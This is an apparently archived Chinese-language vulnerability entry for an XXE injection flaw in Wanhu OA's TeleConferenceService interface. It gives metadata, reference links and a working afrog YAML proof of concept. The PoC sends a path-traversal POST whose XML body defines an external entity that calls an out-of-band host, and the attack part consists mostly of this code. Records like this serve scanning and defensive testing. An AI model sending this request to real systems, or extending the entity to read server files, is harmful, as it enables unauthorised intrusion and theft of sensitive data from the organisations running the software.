---
title: 'wanhu-oa-tele-conference-service-xxe: 万户OA TeleConferenceService XXE注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 万户
product: 万户OA TeleConferenceService
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-tele-conference-service-xxe.yaml
biupoc_url: https://poc.biu.life/ti/x8b4GHVBWq3FFllCh0I2uk3MHYTQB6XHaoJO51QSR1AXHV7JA--wKlqMG9TGy1_Vd5elOXKRRuteBgrXdkzIdi7bGRtv3DM3otRcZc3496KcNTKxdBTLvnLlEy7UmrTb
references:
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20TeleConferenceService%20XXE%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://www.ddpoc.com/DVB-2024-7969.html
- https://blog.csdn.net/qq_41901122/article/details/119257245
- https://pentest-tools.com/vulnerabilities-exploits/wanhu-oa-teleconferenceservice-interface-xml-external-entity-injection_25532
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E4%B8%87%E6%88%B7OA%20TeleConferenceService%20XXE%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/1229.html
---

# wanhu-oa-tele-conference-service-xxe: 万户OA TeleConferenceService XXE注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/x8b4GHVBWq3FFllCh0I2uk3MHYTQB6XHaoJO51QSR1AXHV7JA--wKlqMG9TGy1_Vd5elOXKRRuteBgrXdkzIdi7bGRtv3DM3otRcZc3496KcNTKxdBTLvnLlEy7UmrTb) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：万户OA TeleConferenceService
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

万户OA TeleConferenceService接口存在XXE注入漏洞，攻击者通过漏洞可以继续XXE注入获取服务器敏感信息app="万户网络-ezOFFICE"

## PoC

```yaml
id: wanhu-oa-tele-conference-service-xxe

info:
  name: 万户OA TeleConferenceService XXE注入漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |
    万户OA TeleConferenceService接口存在XXE注入漏洞，攻击者通过漏洞可以继续XXE注入获取服务器敏感信息
    app="万户网络-ezOFFICE"
  tags: wanhu,oa,xxe
  created: 2024/02/26

set:
  oob: oob()
  oobHTTP: oob.HTTP
rules:
  r0:
    request:
      method: POST
      path: /defaultroot/iWebOfficeSign/OfficeServer.jsp/../../TeleConferenceService
      body: |
        <?xml version="1.0" encoding="UTF-8" ?>
        <!DOCTYPE ANY [
        <!ENTITY xxe SYSTEM "{{oobHTTP}}" >]>        
        <value>&xxe;</value>
    expression: oobCheck(oob, oob.ProtocolHTTP, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_wanhu-oa-tele-conference-service-xxe-万户oa-teleconferenceservice-xxe注入漏洞.yaml`](../../pocs/2025/2025_wanhu-oa-tele-conference-service-xxe-万户oa-teleconferenceservice-xxe注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-tele-conference-service-xxe.yaml
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20TeleConferenceService%20XXE%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://www.ddpoc.com/DVB-2024-7969.html
- https://blog.csdn.net/qq_41901122/article/details/119257245
- https://pentest-tools.com/vulnerabilities-exploits/wanhu-oa-teleconferenceservice-interface-xml-external-entity-injection_25532
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E4%B8%87%E6%88%B7OA%20TeleConferenceService%20XXE%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/1229.html
